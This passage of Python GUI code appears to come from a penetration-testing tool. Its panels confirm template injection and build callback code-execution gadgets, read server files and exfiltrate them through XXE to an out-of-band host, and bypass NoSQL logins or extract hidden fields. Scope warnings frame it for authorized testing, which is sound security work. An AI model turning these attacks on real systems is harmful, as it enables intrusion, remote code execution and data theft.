        trow = QHBoxLayout()
        trow.addWidget(QLabel("Target"))
        self.st_url = mono(QLineEdit())
        self.st_url.setPlaceholderText("https://app.target/greet?name=WYRM")
        trow.addWidget(self.st_url, 1)
        v.addLayout(trow)

        irow = QHBoxLayout()
        irow.addWidget(QLabel("Inject via"))
        self.st_where = QComboBox()
        self.st_where.addItems(["Query param", "Body form field", "Body (raw)", "Cookie", "Header"])
        irow.addWidget(self.st_where)
        irow.addWidget(QLabel("Name"))
        self.st_name = mono(QLineEdit())
        self.st_name.setPlaceholderText("name")
        self.st_name.setFixedWidth(140)
        irow.addWidget(self.st_name)
        irow.addWidget(QLabel("Watch"))
        self.st_timeout = QSpinBox()
        self.st_timeout.setRange(5, 60)
        self.st_timeout.setValue(20)
        self.st_timeout.setSuffix(" s")
        irow.addWidget(self.st_timeout)
        irow.addStretch(1)
        v.addLayout(irow)

        crow = QHBoxLayout()
        cb = QPushButton("Confirm SSTI (arithmetic)")
        cb.setObjectName("Primary")
        cb.setToolTip("Send one arithmetic probe per template syntax and detect which one the server evaluates")
        cb.clicked.connect(self._ssti_confirm)
        crow.addWidget(cb)
        fb = QPushButton("Fingerprint engine")
        fb.setToolTip("Send the follow-up probe that tells the exact engine apart (Jinja2 vs Twig, …)")
        fb.clicked.connect(self._ssti_fingerprint)
        crow.addWidget(fb)
        crow.addStretch(1)
        v.addLayout(crow)

        erow = QHBoxLayout()
        erow.addWidget(QLabel("Engine"))
        self.st_engine = QComboBox()
        self.st_engine.addItems(["Jinja2", "Twig", "Nunjucks", "Freemarker", "Velocity", "Smarty", "Mako",
                                 "ERB", "EJS", "Thymeleaf", "Razor", "Handlebars"])
        erow.addWidget(self.st_engine)
        bg = QPushButton("Build RCE gadget")
        bg.setToolTip("Arm an OOB token and build the chosen engine's benign code-execution gadget")
        bg.clicked.connect(self._ssti_build)
        erow.addWidget(bg)
        sb = QPushButton("Send && watch OOB")
        sb.setToolTip("Inject the gadget and watch the OOB listener for the callback (proof of RCE)")
        sb.clicked.connect(self._ssti_send)
        erow.addWidget(sb)
        erow.addStretch(1)
        v.addLayout(erow)

        v.addWidget(QLabel("Gadget to send (filled by ‘Build RCE gadget’)"))
        self.st_blob = mono(QPlainTextEdit())
        self.st_blob.setFixedHeight(48)
        v.addWidget(self.st_blob)

        self.st_out = QTextBrowser()
        self.st_out.setOpenLinks(False)
        v.addWidget(self.st_out, 1)
        return w

    def _ssti_guard(self, host: str) -> bool:
        eng = self.win.engagement
        if eng and eng.scope and not eng.in_scope(host) and host not in self._confirmed_hosts:
            ok = QMessageBox.question(
                self, "Send a template-injection probe to an out-of-scope host?",
                f"<b>{host}</b> is not in the scope of engagement '{eng.name}'.\n\n"
                "Only test systems you are authorized to test. Proceed?",
                QMessageBox.StandardButton.Yes | QMessageBox.StandardButton.No, QMessageBox.StandardButton.No)
            if ok != QMessageBox.StandardButton.Yes:
                return False
            self._confirmed_hosts.add(host)
        return True

    def _ssti_target(self):
        """(base, host) from the Target box, or (None, None) with a toast."""
        raw = self.st_url.text().strip()
        if not raw:
            self.win.toast("Enter a target URL first.", 3000)
            return None, None
        base = raw if "://" in raw else "https://" + raw
        host = urlparse(base).hostname
        if not host:
            self.win.toast("Enter a valid URL.", 3000)
            return None, None
        return base, host

    @staticmethod
    def _ssti_request(base, where, name, payload):
        """Shape one request that carries `payload` at the chosen injection point. Returns
        (method, target, headers, data)."""
        from urllib.parse import parse_qsl, urlencode, urlsplit, urlunsplit
        headers, data, target, method = {}, None, base, "GET"
        if where == "Query param":
            sp = urlsplit(base)
            q = dict(parse_qsl(sp.query))
            q[name] = payload
            target = urlunsplit((sp.scheme, sp.netloc, sp.path, urlencode(q), sp.fragment))
        elif where == "Body form field":
            data, method = {name: payload}, "POST"
        elif where == "Body (raw)":
            data, method = payload.encode("utf-8", "ignore"), "POST"
        elif where == "Cookie":
            headers["Cookie"] = f"{name}={payload}"
        else:  # Header
            headers[name or "X-Wyrm"] = payload
        return method, target, headers, data

    def _ssti_confirm(self):
        base, host = self._ssti_target()
        if not base:
            return
        if not self._ssti_guard(host):
            return
        import random as _r
        a, b = ssti.random_operands(_r.Random())
        probes = ssti.arithmetic_probes(a, b)
        where = self.st_where.currentText()
        name = self.st_name.text().strip() or "name"
        timeout = min(float(self.st_timeout.value()), 20.0)
        px = self.win.proxies() if hasattr(self.win, "proxies") else None
        vf = self.win.verify_tls() if hasattr(self.win, "verify_tls") else True
        self.st_out.setHtml(f"<p style='color:#8d8d8d'>Sending {len(probes)} arithmetic probes "
                            f"(operands {a}×{b}={a*b})…</p>")

        def work():
            import requests
            results = []
            for p in probes:
                method, target, headers, data = self._ssti_request(base, where, name, p["payload"])
                body = ""
                try:
                    resp = requests.request(method, target, headers=headers, data=data, timeout=timeout,
                                            proxies=px, verify=vf, allow_redirects=False)
                    body = resp.text or ""
                except Exception as e:  # noqa: BLE001
                    results.append({"family": p["family"], "err": str(e)})
                    continue
                ev = ssti.evaluated(body, p["product"], p["payload"])
                results.append({"family": p["family"], "payload": p["payload"], "product": p["product"],
                                "reflected": ev["reflected"], "evaluated": ev["evaluated"]})
            return results

        self.win.runner.run(work, self._ssti_confirm_show)

    def _ssti_confirm_show(self, ok, result):
        if not ok:
            self.st_out.setHtml(f"<pre style='color:#da1e28;white-space:pre-wrap'>Probe failed: "
                                f"{escape(str(result))}</pre>")
            return
        evaluating = [r["family"] for r in result if r.get("evaluated")]
        self._st_eval_families = evaluating
        rows = ["<table cellpadding=4 style='border-collapse:collapse'>",
                "<tr style='color:#8d8d8d'><th align=left>Syntax</th><th align=left>Probe</th>"
                "<th align=left>Result</th></tr>"]
        for r in result:
            if r.get("err"):
                verdict_cell = f"<span style='color:#ff832b'>error: {escape(r['err'][:60])}</span>"
                pay = ""
            else:
                pay = f"<code>{escape(r['payload'])}</code>"
                if r["evaluated"]:
                    verdict_cell = "<span style='color:#da1e28'><b>evaluated → SSTI</b></span>"
                elif r["reflected"]:
                    verdict_cell = "<span style='color:#8d8d8d'>reflected only</span>"
                else:
                    verdict_cell = "<span style='color:#8d8d8d'>no echo</span>"
            rows.append(f"<tr><td>{escape(r['family'])}</td><td>{pay}</td><td>{verdict_cell}</td></tr>")
        rows.append("</table>")
        v = ssti.verdict_eval(bool(evaluating))
        head = ("#da1e28", "⚠ SSTI confirmed") if evaluating else ("#8d8d8d", "No template evaluation")
        parts = [f"<p style='color:{head[0]}'><b>{head[1]}</b></p>",
                 f"<p style='color:#8d8d8d'>{escape(v['detail'])}</p>", "".join(rows)]
        if evaluating:
            engines = ssti.candidate_engines(evaluating)
            parts.append(f"<p style='color:#8d8d8d'>Candidate engines: <b>{escape(', '.join(engines))}</b>. "
                         "Press <b>Fingerprint engine</b> to pin the exact one, then build the RCE gadget.</p>")
            first = ssti.candidate_engines(evaluating)
            if first:
                self.st_engine.setCurrentText(first[0])
        self.st_out.setHtml("".join(parts))

    def _ssti_fingerprint(self):
        fams = getattr(self, "_st_eval_families", [])
        if not fams:
            self.win.toast("Run ‘Confirm SSTI’ first — fingerprinting needs a syntax that evaluated.", 3500)
            return
        family = fams[0]
        probe = ssti.narrowing_probe(family)
        if not probe:
            self.win.toast("No fingerprint probe for that syntax; pick the engine manually.", 3000)
            return
        base, host = self._ssti_target()
        if not base or not self._ssti_guard(host):
            return
        where = self.st_where.currentText()
        name = self.st_name.text().strip() or "name"
        timeout = min(float(self.st_timeout.value()), 20.0)
        px = self.win.proxies() if hasattr(self.win, "proxies") else None
        vf = self.win.verify_tls() if hasattr(self.win, "verify_tls") else True
        self.st_out.setHtml(f"<p style='color:#8d8d8d'>Fingerprinting <b>{escape(family)}</b> with "
                            f"<code>{escape(probe['payload'])}</code>…</p>")

        def work():
            import requests
            method, target, headers, data = self._ssti_request(base, where, name, probe["payload"])
            resp = requests.request(method, target, headers=headers, data=data, timeout=timeout,
                                    proxies=px, verify=vf, allow_redirects=False)
            return ssti.identify_engine(family, resp.text or "")

        self.win.runner.run(work, lambda ok, r: self._ssti_fp_show(ok, r, probe))

    def _ssti_fp_show(self, ok, result, probe):
        if not ok:
            self.st_out.setHtml(f"<pre style='color:#da1e28;white-space:pre-wrap'>Fingerprint failed: "
                                f"{escape(str(result))}</pre>")
            return
        self.st_engine.setCurrentText(result)
        self.st_out.setHtml(f"<p style='color:#24a148'>Engine fingerprint: <b>{escape(result)}</b></p>"
                            f"<p style='color:#8d8d8d'>{escape(probe['note'])} The Engine selector is set — "
                            "press <b>Build RCE gadget</b> for a benign OOB proof, or stop here (the arithmetic "
                            "eval already confirms SSTI).</p>")

    def _ssti_oob(self):
        oobp = getattr(getattr(self.win, "security", None), "oob", None)
        if oobp is None or not oobp.oob_active():
            self.st_out.setHtml("<p style='color:#ff832b'>Start the <b>OOB Interactions</b> listener first "
                                "(OOB Interactions tab → Start) — the RCE proof needs a callback URL.</p>")
            return None
        return oobp

    def _ssti_build(self):
        oobp = self._ssti_oob()
        if oobp is None:
            return
        token = secrets.token_hex(5)
        url = oobp.oob_payload(token)
        if not url:
            self.st_out.setHtml("<p style='color:#ff832b'>OOB listener isn't ready — open OOB Interactions and "
                                "Start it.</p>")
            return
        self._st_token = token
        engine = self.st_engine.currentText()
        p = ssti.rce_payloads(engine, url)
        parts = [f"<p><b>Engine:</b> {escape(engine)}</p>",
                 f"<p><b>Benign command:</b> <code>{escape(p['cmd'])}</code></p>",
                 f"<p style='color:#8d8d8d'>{escape(p['note'])}</p>"]
        if p.get("ready"):
            self.st_blob.setPlainText(p["payload"])
            parts.append("<p style='color:#24a148'>Gadget ready in the box below. Press "
                         "<b>Send &amp; watch OOB</b>.</p>")
        else:
            parts.append("<p style='color:#ff832b'>No built-in gadget for this engine — the arithmetic eval "
                         "already proves SSTI; craft a gadget by hand if you need the RCE step.</p>")
        parts.append(f"<p style='color:#8d8d8d'>Callback token: <code>{escape(token)}</code></p>")
        self.st_out.setHtml("".join(parts))

    def _ssti_send(self):
        base, host = self._ssti_target()
        if not base:
            return
        blob = self.st_blob.toPlainText().strip()
        token = getattr(self, "_st_token", None)
        if not blob or not token:
            self.win.toast("Press ‘Build RCE gadget’ first — it arms the OOB token and fills the gadget.", 3500)
            return
        oobp = self._ssti_oob()
        if oobp is None:
            return
        if not self._ssti_guard(host):
            return
        where = self.st_where.currentText()
        name = self.st_name.text().strip() or "name"
        timeout = float(self.st_timeout.value())
        px = self.win.proxies() if hasattr(self.win, "proxies") else None
        vf = self.win.verify_tls() if hasattr(self.win, "verify_tls") else True
        self.st_out.setHtml("<p style='color:#8d8d8d'>Sending the gadget and watching the OOB listener…</p>")

        def work():
            import time as _t

            import requests
            method, target, headers, data = self._ssti_request(base, where, name, blob)
            sent, err = True, ""
            try:
                requests.request(method, target, headers=headers, data=data, timeout=min(timeout, 20.0),
                                 proxies=px, verify=vf, allow_redirects=False)
            except Exception as e:  # noqa: BLE001
                sent, err = False, str(e)
            hit, waited = False, 0.0
            while waited < timeout:
                if oobp.oob_hit(token):
                    hit = True
                    break
                _t.sleep(0.5)
                waited += 0.5
            return {"sent": sent, "err": err, "hit": hit}

        self.win.runner.run(work, self._ssti_send_show)

    def _ssti_send_show(self, ok, result):
        if not ok:
            self.st_out.setHtml(f"<pre style='color:#da1e28;white-space:pre-wrap'>Send failed: "
                                f"{escape(str(result))}</pre>")
            return
        v = ssti.verdict_rce(result["hit"])
        if v["confirmed"]:
            colour, head = "#da1e28", "⚠ RCE confirmed — the template engine ran our command (OOB callback)"
        elif result["sent"]:
            colour, head = "#8d8d8d", "Gadget sent — no callback within the watch window"
        else:
            colour, head = "#ff832b", "Could not send the gadget"
        parts = [f"<p style='color:{colour}'><b>{escape(head)}</b></p>",
                 f"<p style='color:#8d8d8d'>{escape(v['detail'])}</p>"]
        if not result["sent"] and result.get("err"):
            parts.append(f"<pre style='color:#da1e28;white-space:pre-wrap'>{escape(result['err'])}</pre>")
        self.st_out.setHtml("".join(parts))

    # ---------------------------------------------------------------- XML external entity (XXE)
    def _xxe(self):
        w = QWidget()
        v = QVBoxLayout(w)
        info = QLabel(
            "<b>XXE proof.</b> Turn a <i>suspected</i> XML external-entity bug into a confirmed one — "
            "<b>non-destructively</b>. Paste the captured XML request body; Wyrm grafts a <code>&lt;!DOCTYPE&gt;</code> "
            "that defines an external entity and references it. <b>Confirm blind (OOB)</b> points that entity at the "
            "OOB listener — a single callback proves the parser resolved it. <b>Confirm file read</b> reads a local "
            "system file and checks its signature came back (arbitrary file disclosure). When the file isn't "
            "reflected, <b>Build exfil DTD</b> emits the parameter-entity chain to exfiltrate it out-of-band. "
            "In-scope targets only.")
        info.setWordWrap(True)
        info.setObjectName("Muted")
        v.addWidget(info)

        trow = QHBoxLayout()
        trow.addWidget(QLabel("Target"))
        self.xx_url = mono(QLineEdit())
        self.xx_url.setPlaceholderText("https://app.target/api/order")
        trow.addWidget(self.xx_url, 1)
        trow.addWidget(QLabel("Method"))
        self.xx_method = QComboBox()
        self.xx_method.addItems(["POST", "PUT", "PATCH"])
        trow.addWidget(self.xx_method)
        trow.addWidget(QLabel("Watch"))
        self.xx_timeout = QSpinBox()
        self.xx_timeout.setRange(5, 60)
        self.xx_timeout.setValue(20)
        self.xx_timeout.setSuffix(" s")
        trow.addWidget(self.xx_timeout)
        v.addLayout(trow)

        v.addWidget(QLabel("XML request body (the captured request — edited copy is sent)"))
        self.xx_body = mono(QPlainTextEdit())
        self.xx_body.setPlaceholderText('<?xml version="1.0"?>\n<order><item>book</item></order>')
        self.xx_body.setPlainText('<?xml version="1.0"?>\n<order><item>book</item></order>')
        self.xx_body.setFixedHeight(84)
        v.addWidget(self.xx_body)

        brow = QHBoxLayout()
        ob = QPushButton("Confirm blind (OOB)")
        ob.setObjectName("Primary")
        ob.setToolTip("Point an external entity at the OOB listener and watch for the callback (blind XXE proof)")
        ob.clicked.connect(self._xxe_oob_confirm)
        brow.addWidget(ob)
        fb = QPushButton("Confirm file read")
        fb.setToolTip("Read the selected local file through an entity and check its signature came back in-band")
        fb.clicked.connect(self._xxe_file)
        brow.addWidget(fb)
        brow.addWidget(QLabel("File"))
        self.xx_file = QComboBox()
        self.xx_file.addItems([p for p, _n in xxe.FILE_TARGETS])
        self.xx_file.setToolTip("Which local file to read once arbitrary file disclosure is confirmed")
        brow.addWidget(self.xx_file, 1)
        v.addLayout(brow)

        vrow = QHBoxLayout()
        db = QPushButton("Build exfil DTD")
        db.setToolTip("Emit the parameter-entity DTD + payload to exfiltrate a file out-of-band (blind + data)")
        db.clicked.connect(self._xxe_exfil)
        vrow.addWidget(db)
        xb = QPushButton("XInclude / SVG variants")
        xb.setToolTip("Payloads for when you can't control the DOCTYPE (XInclude) or for an SVG-accepting upload")
        xb.clicked.connect(self._xxe_variants)
        vrow.addWidget(xb)
        vrow.addStretch(1)
        v.addLayout(vrow)

        self.xx_out = QTextBrowser()
        self.xx_out.setOpenLinks(False)
        v.addWidget(self.xx_out, 1)
        return w

    def _xxe_guard(self, host: str) -> bool:
        eng = self.win.engagement
        if eng and eng.scope and not eng.in_scope(host) and host not in self._confirmed_hosts:
            ok = QMessageBox.question(
                self, "Send an XXE probe to an out-of-scope host?",
                f"<b>{host}</b> is not in the scope of engagement '{eng.name}'.\n\n"
                "Only test systems you are authorized to test. Proceed?",
                QMessageBox.StandardButton.Yes | QMessageBox.StandardButton.No, QMessageBox.StandardButton.No)
            if ok != QMessageBox.StandardButton.Yes:
                return False
            self._confirmed_hosts.add(host)
        return True

    def _xxe_target(self):
        """(base, host) from the Target box, or (None, None) with a toast."""
        raw = self.xx_url.text().strip()
        if not raw:
            self.win.toast("Enter a target URL first.", 3000)
            return None, None
        base = raw if "://" in raw else "https://" + raw
        host = urlparse(base).hostname
        if not host:
            self.win.toast("Enter a valid URL.", 3000)
            return None, None
        return base, host

    def _xxe_body(self):
        body = self.xx_body.toPlainText().strip()
        if not body:
            self.win.toast("Paste the XML request body first.", 3000)
            return None
        if not xxe.is_xml({"Content-Type": "application/xml"}, body):
            self.win.toast("That body doesn't look like XML.", 3000)
            return None
        return body

    def _xxe_send(self, base, payload, timeout):
        """Send `payload` as the chosen method with an XML content-type. Returns the requests.Response or raises."""
        import requests
        px = self.win.proxies() if hasattr(self.win, "proxies") else None
        vf = self.win.verify_tls() if hasattr(self.win, "verify_tls") else True
        return requests.request(self.xx_method.currentText(), base,
                                headers={"Content-Type": "application/xml"},
                                data=payload.encode("utf-8", "ignore"),
                                timeout=min(float(timeout), 20.0), proxies=px, verify=vf, allow_redirects=False)

    def _xxe_oob(self):
        oobp = getattr(getattr(self.win, "security", None), "oob", None)
        if oobp is None or not oobp.oob_active():
            self.xx_out.setHtml("<p style='color:#ff832b'>Start the <b>OOB Interactions</b> listener first "
                                "(OOB Interactions tab → Start) — the blind proof needs a callback URL.</p>")
            return None
        return oobp

    def _xxe_oob_confirm(self):
        base, host = self._xxe_target()
        if not base:
            return
        body = self._xxe_body()
        if body is None:
            return
        if not self._xxe_guard(host):
            return
        oobp = self._xxe_oob()
        if oobp is None:
            return
        token = secrets.token_hex(5)
        url = oobp.oob_payload(token)
        if not url:
            self.xx_out.setHtml("<p style='color:#ff832b'>OOB listener isn't ready — open OOB Interactions and "
                                "Start it.</p>")
            return
        payload = xxe.oob_payload(body, url)
        if payload is None:
            self.xx_out.setHtml("<p style='color:#ff832b'>Couldn't graft the entity — the body already has a "
                                "DOCTYPE, or has no text element to carry the reference. Remove an existing "
                                "DOCTYPE, or use the XInclude variant.</p>")
            return
        timeout = float(self.xx_timeout.value())
        self.xx_out.setHtml("<p style='color:#8d8d8d'>Sending the external-entity payload and watching the OOB "
                            "listener…</p>")

        def work():
            import time as _t
            sent, err = True, ""
            try:
                self._xxe_send(base, payload, timeout)
            except Exception as e:  # noqa: BLE001
                sent, err = False, str(e)
            hit, waited = False, 0.0
            while waited < timeout:
                if oobp.oob_hit(token):
                    hit = True
                    break
                _t.sleep(0.5)
                waited += 0.5
            return {"sent": sent, "err": err, "hit": hit, "payload": payload}

        self.win.runner.run(work, self._xxe_oob_show)

    def _xxe_oob_show(self, ok, result):
        if not ok:
            self.xx_out.setHtml(f"<pre style='color:#da1e28;white-space:pre-wrap'>Send failed: "
                                f"{escape(str(result))}</pre>")
            return
        v = xxe.verdict_oob(result["hit"])
        if v["confirmed"]:
            colour, head = "#da1e28", "⚠ XXE confirmed — the parser fetched our OOB listener"
        elif result["sent"]:
            colour, head = "#8d8d8d", "Payload sent — no callback within the watch window"
        else:
            colour, head = "#ff832b", "Could not send the payload"
        parts = [f"<p style='color:{colour}'><b>{escape(head)}</b></p>",
                 f"<p style='color:#8d8d8d'>{escape(v['detail'])}</p>",
                 f"<p style='color:#8d8d8d'>Payload sent:</p>"
                 f"<pre style='white-space:pre-wrap'>{escape(result['payload'])}</pre>"]
        if not result["sent"] and result.get("err"):
            parts.append(f"<pre style='color:#da1e28;white-space:pre-wrap'>{escape(result['err'])}</pre>")
        self.xx_out.setHtml("".join(parts))

    def _xxe_file(self):
        base, host = self._xxe_target()
        if not base:
            return
        body = self._xxe_body()
        if body is None:
            return
        if not self._xxe_guard(host):
            return
        path = self.xx_file.currentText()
        payload = xxe.file_read_payload(body, path)
        if payload is None:
            self.xx_out.setHtml("<p style='color:#ff832b'>Couldn't graft the entity — the body already has a "
                                "DOCTYPE, or has no text element to carry the reference.</p>")
            return
        timeout = float(self.xx_timeout.value())
        self.xx_out.setHtml(f"<p style='color:#8d8d8d'>Reading <code>{escape(path)}</code> through an external "
                            "entity…</p>")

        def work():
            resp = self._xxe_send(base, payload, timeout)
            text = resp.text or ""
            return {"leaked": xxe.file_leaked(text), "status": resp.status_code,
                    "snippet": text[:400], "path": path, "payload": payload}

        self.win.runner.run(work, self._xxe_file_show)

    def _xxe_file_show(self, ok, result):
        if not ok:
            self.xx_out.setHtml(f"<pre style='color:#da1e28;white-space:pre-wrap'>Read failed: "
                                f"{escape(str(result))}</pre>")
            return
        v = xxe.verdict_file(result["leaked"])
        colour = "#da1e28" if v["confirmed"] else "#8d8d8d"
        head = "⚠ XXE file disclosure confirmed" if v["confirmed"] else "No file signature in the response"
        parts = [f"<p style='color:{colour}'><b>{escape(head)}</b></p>",
                 f"<p style='color:#8d8d8d'>{escape(v['detail'])}</p>"]
        if v["confirmed"]:
            note = xxe.read_leads(result["path"])
            if note:
                parts.append(f"<p style='color:#8d8d8d'>Escalation: {escape(note)}</p>")
        parts.append(f"<p style='color:#8d8d8d'>Response (status {escape(str(result['status']))}):</p>"
                     f"<pre style='white-space:pre-wrap'>{escape(result['snippet'])}</pre>")
        self.xx_out.setHtml("".join(parts))

    def _xxe_exfil(self):
        base, _host = self._xxe_target()
        body = self.xx_body.toPlainText().strip()
        path = self.xx_file.currentText()
        oobp = self._xxe_oob()
        oob_base = ""
        if oobp is not None:
            oob_base = (oobp.oob_payload("") or "").rstrip("/")
        if not oob_base:
            oob_base = "http://YOUR-OOB-HOST:8000"
        dtd = xxe.param_entity_dtd(oob_base, path)
        dtd_url = f"{oob_base}/evil.dtd"
        payload = xxe.param_entity_payload(body, dtd_url) if body else None
        parts = [
            "<p style='color:#8d8d8d'><b>Out-of-band exfiltration (blind + data).</b> Use this when the file "
            "isn't reflected in the response. Two steps:</p>",
            f"<p style='color:#8d8d8d'>1. Host this DTD at <code>{escape(dtd_url)}</code> (a path your target "
            "can reach):</p>",
            f"<pre style='white-space:pre-wrap'>{escape(dtd)}</pre>",
            "<p style='color:#8d8d8d'>2. Send this request body — it pulls in the DTD; the file arrives as the "
            "query string on the OOB listener:</p>",
        ]
        if payload is not None:
            parts.append(f"<pre style='white-space:pre-wrap'>{escape(payload)}</pre>")
        else:
            parts.append("<p style='color:#ff832b'>Paste an XML body (without an existing DOCTYPE) to generate "
                         "the request payload.</p>")
        self.xx_out.setHtml("".join(parts))

    def _xxe_variants(self):
        path = self.xx_file.currentText()
        oobp = self._xxe_oob()
        oob_url = ""
        if oobp is not None:
            oob_url = oobp.oob_payload("TOKEN") or ""
        if not oob_url:
            oob_url = "http://YOUR-OOB-HOST:8000/TOKEN"
        xi = xxe.xinclude_payload(path)
        svg = xxe.svg_payload(oob_url)
        parts = [
            "<p style='color:#8d8d8d'><b>XInclude</b> — for when user input is grafted into a server-side XML "
            "document and you can't control the <code>DOCTYPE</code> (classic entities are out):</p>",
            f"<pre style='white-space:pre-wrap'>{escape(xi)}</pre>",
            "<p style='color:#8d8d8d'><b>SVG</b> — XXE through an image/SVG upload or an SVG-accepting "
            "endpoint (point it at your OOB listener):</p>",
            f"<pre style='white-space:pre-wrap'>{escape(svg)}</pre>",
        ]
        self.xx_out.setHtml("".join(parts))

    # ---------------------------------------------------------------- NoSQL injection
    def _nosql(self):
        w = QWidget()
        v = QVBoxLayout(w)
        info = QLabel(
            "<b>NoSQL-injection proof.</b> Turn a <i>suspected</i> MongoDB-style injection into a confirmed one — "
            "<b>non-destructively</b>. Paste the captured JSON body; Wyrm swaps a string field for a query "
            "<b>operator object</b> (<code>{\"$ne\":null}</code>, <code>{\"$gt\":\"\"}</code>, "
            "<code>{\"$regex\":\".*\"}</code>) and compares the result. <b>Test operators</b> proves the value "
            "reaches the query as structure; <b>Auth bypass</b> builds the no-password login bodies; "
            "<b>Extract field</b> recovers a hidden value character by character with <code>$regex</code> anchors. "
            "In-scope targets only.")
        info.setWordWrap(True)
        info.setObjectName("Muted")
        v.addWidget(info)

        trow = QHBoxLayout()
        trow.addWidget(QLabel("Target"))
        self.nq_url = mono(QLineEdit())
        self.nq_url.setPlaceholderText("https://app.target/api/login")
        trow.addWidget(self.nq_url, 1)
        trow.addWidget(QLabel("Method"))
        self.nq_method = QComboBox()
        self.nq_method.addItems(["POST", "PUT", "PATCH", "GET"])
        trow.addWidget(self.nq_method)
        v.addLayout(trow)

        v.addWidget(QLabel("JSON request body (the captured request — edited copy is sent)"))
        self.nq_body = mono(QPlainTextEdit())
        self.nq_body.setPlaceholderText('{"username": "admin", "password": "guess"}')
        self.nq_body.setPlainText('{"username": "admin", "password": "guess"}')
        self.nq_body.setFixedHeight(72)
        self.nq_body.textChanged.connect(self._nosql_refresh_fields)
        v.addWidget(self.nq_body)

        frow = QHBoxLayout()
        frow.addWidget(QLabel("Field"))
        self.nq_field = QComboBox()
        self.nq_field.setToolTip("Which JSON field to inject the operator into")
        frow.addWidget(self.nq_field)
        frow.addWidget(QLabel("User field"))
        self.nq_user = mono(QLineEdit())
        self.nq_user.setText("username")
        self.nq_user.setFixedWidth(110)
        frow.addWidget(self.nq_user)
        frow.addWidget(QLabel("Pass field"))
        self.nq_pass = mono(QLineEdit())
        self.nq_pass.setText("password")
        self.nq_pass.setFixedWidth(110)
        frow.addWidget(self.nq_pass)
        frow.addStretch(1)
        v.addLayout(frow)

        mrow = QHBoxLayout()
        mrow.addWidget(QLabel("Success marker (optional)"))
        self.nq_marker = mono(QLineEdit())
        self.nq_marker.setPlaceholderText("a string shown only on success, e.g. Welcome or a token")
        mrow.addWidget(self.nq_marker, 1)
        v.addLayout(mrow)

        brow = QHBoxLayout()
        ob = QPushButton("Test operators")
        ob.setObjectName("Primary")
        ob.setToolTip("Swap the chosen field for each operator object and compare to the original response")
        ob.clicked.connect(self._nosql_operators)
        brow.addWidget(ob)
        ab = QPushButton("Auth bypass")
        ab.setToolTip("Send the no-password login-bypass bodies and detect a successful login")
        ab.clicked.connect(self._nosql_bypass)
        brow.addWidget(ab)
        eb = QPushButton("Extract field (blind)")
        eb.setToolTip("Recover a hidden field value character by character via $regex anchors")
        eb.clicked.connect(self._nosql_extract)
        brow.addWidget(eb)
        brow.addWidget(QLabel("Charset"))
        self.nq_charset = QComboBox()
        self.nq_charset.addItems(["printable", "alnum", "lower", "hex"])
        brow.addWidget(self.nq_charset)
        brow.addStretch(1)
        v.addLayout(brow)

        self.nq_out = QTextBrowser()
        self.nq_out.setOpenLinks(False)
        v.addWidget(self.nq_out, 1)
        self._nosql_refresh_fields()
        return w

    def _nosql_refresh_fields(self):
        cur = self.nq_field.currentText() if hasattr(self, "nq_field") else ""
        fields = nosql.parse_fields(self.nq_body.toPlainText().strip())
        self.nq_field.blockSignals(True)
        self.nq_field.clear()
        self.nq_field.addItems(fields)
        if cur in fields:
            self.nq_field.setCurrentText(cur)
        elif "password" in fields:
            self.nq_field.setCurrentText("password")
        self.nq_field.blockSignals(False)

    def _nosql_guard(self, host: str) -> bool:
        eng = self.win.engagement
        if eng and eng.scope and not eng.in_scope(host) and host not in self._confirmed_hosts:
            ok = QMessageBox.question(
                self, "Send a NoSQL-injection probe to an out-of-scope host?",
                f"<b>{host}</b> is not in the scope of engagement '{eng.name}'.\n\n"
                "Only test systems you are authorized to test. Proceed?",
                QMessageBox.StandardButton.Yes | QMessageBox.StandardButton.No, QMessageBox.StandardButton.No)
            if ok != QMessageBox.StandardButton.Yes:
                return False
            self._confirmed_hosts.add(host)
        return True

    def _nosql_target(self):
        raw = self.nq_url.text().strip()
        if not raw:
            self.win.toast("Enter a target URL first.", 3000)
            return None, None
        base = raw if "://" in raw else "https://" + raw
        host = urlparse(base).hostname
        if not host:
            self.win.toast("Enter a valid URL.", 3000)
            return None, None
        return base, host

    def _nosql_body(self):
        body = self.nq_body.toPlainText().strip()
        if not body:
            self.win.toast("Paste the JSON request body first.", 3000)
            return None
        if not nosql.is_json({"Content-Type": "application/json"}, body):
            self.win.toast("That body isn't valid JSON.", 3000)
            return None
        return body

    def _nosql_send(self, base, body):
        """Send `body` as JSON with the chosen method. Returns a dict {status, text} or raises."""
        import requests
        px = self.win.proxies() if hasattr(self.win, "proxies") else None
        vf = self.win.verify_tls() if hasattr(self.win, "verify_tls") else True
        method = self.nq_method.currentText()
        kw = {"headers": {"Content-Type": "application/json"}, "timeout": 15, "proxies": px,
              "verify": vf, "allow_redirects": False}
        if method == "GET":
            kw["params"] = {"q": body}
        else:
            kw["data"] = body.encode("utf-8", "ignore")
        r = requests.request(method, base, **kw)
        return {"status": r.status_code, "text": r.text or ""}

    def _nosql_operators(self):
        base, host = self._nosql_target()
        if not base:
            return
        body = self._nosql_body()
        if body is None:
            return
        field = self.nq_field.currentText().strip()
        if not field:
            self.win.toast("Pick a field to inject.", 3000)
            return
        if not self._nosql_guard(host):
            return
        marker = self.nq_marker.text().strip() or None
        self.nq_out.setHtml(f"<p style='color:#8d8d8d'>Testing operators on <code>{escape(field)}</code>…</p>")

        def work():
            baseline = self._nosql_send(base, body)
            rows = []
            changed_any = False
            for p in nosql.operator_payloads():
                nb = nosql.set_field(body, field, p["op"])
                if nb is None:
                    continue
                try:
                    resp = self._nosql_send(base, nb)
                except Exception as e:  # noqa: BLE001
                    rows.append({"label": p["label"], "err": str(e)})
                    continue
                changed = nosql.is_true(baseline, resp, marker)
                changed_any = changed_any or changed
                rows.append({"label": p["label"], "note": p["note"], "changed": changed,
                             "status": resp["status"], "body": nb})
            return {"baseline": baseline.get("status"), "rows": rows, "changed": changed_any}

        self.win.runner.run(work, self._nosql_operators_show)

    def _nosql_operators_show(self, ok, result):
        if not ok:
            self.nq_out.setHtml(f"<pre style='color:#da1e28;white-space:pre-wrap'>Probe failed: "
                                f"{escape(str(result))}</pre>")
            return
        v = nosql.verdict_operator(result["changed"])
        colour = "#da1e28" if result["changed"] else "#8d8d8d"
        head = "⚠ NoSQL injection confirmed" if result["changed"] else "No operator took effect"
        rows = ["<table cellpadding=4 style='border-collapse:collapse'>",
                "<tr style='color:#8d8d8d'><th align=left>Operator</th><th align=left>Status</th>"
                "<th align=left>Result</th></tr>"]
        for r in result["rows"]:
            if r.get("err"):
                cell = f"<span style='color:#ff832b'>error: {escape(r['err'][:50])}</span>"
                st = ""
            else:
                st = escape(str(r["status"]))
